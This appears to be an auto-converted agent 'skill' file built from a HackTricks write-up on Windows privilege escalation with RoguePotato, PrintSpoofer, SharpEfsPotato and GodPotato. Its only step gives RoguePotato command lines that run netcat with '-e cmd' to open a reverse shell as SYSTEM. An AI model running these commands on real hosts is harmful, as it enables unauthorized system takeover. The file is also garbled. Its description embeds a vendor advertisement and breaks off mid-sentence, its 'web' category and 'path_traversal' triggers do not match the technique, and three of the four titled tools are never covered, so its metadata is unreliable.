---
id: challenge-roguepotato-printspoofer-sharpefspotato-godpotato-f73ed0
name: RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato
description: WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} {% hint style="warning" %} JuicyPotato doesn't work on Windows Server 2019 and Windows 10 build 1809 onwards. However, PrintSpoofer, RoguePotato, SharpEfsPotato, GodPotato can be used to leverage the same 
category: web
triggers: [roguepotato printspoofer sharpefspotato godpotato, path_traversal, unknown, roguepotato, printspoofer, sharpefspotato, godpotato]
tools: [netcat]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-83a76e060e9f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-83a76e060e9f.json` (`TECH-ED0C4A72D03AFD54`)
**Source validation:** `imported`

## When to use

- RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato
- path_traversal
- Unknown

## Steps

### 1. RoguePotato

{% code overflow="wrap" %}

```bash
c:\RoguePotato.exe -r {target_ip} -c "c:\tools\nc.exe {target_ip} 443 -e cmd" -l 9999
# In some old versions you need to use the "-f" param
c:\RoguePotato.exe -r {target_ip} -c "c:\tools\nc.exe {target_ip} 443 -e cmd" -f 9999
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
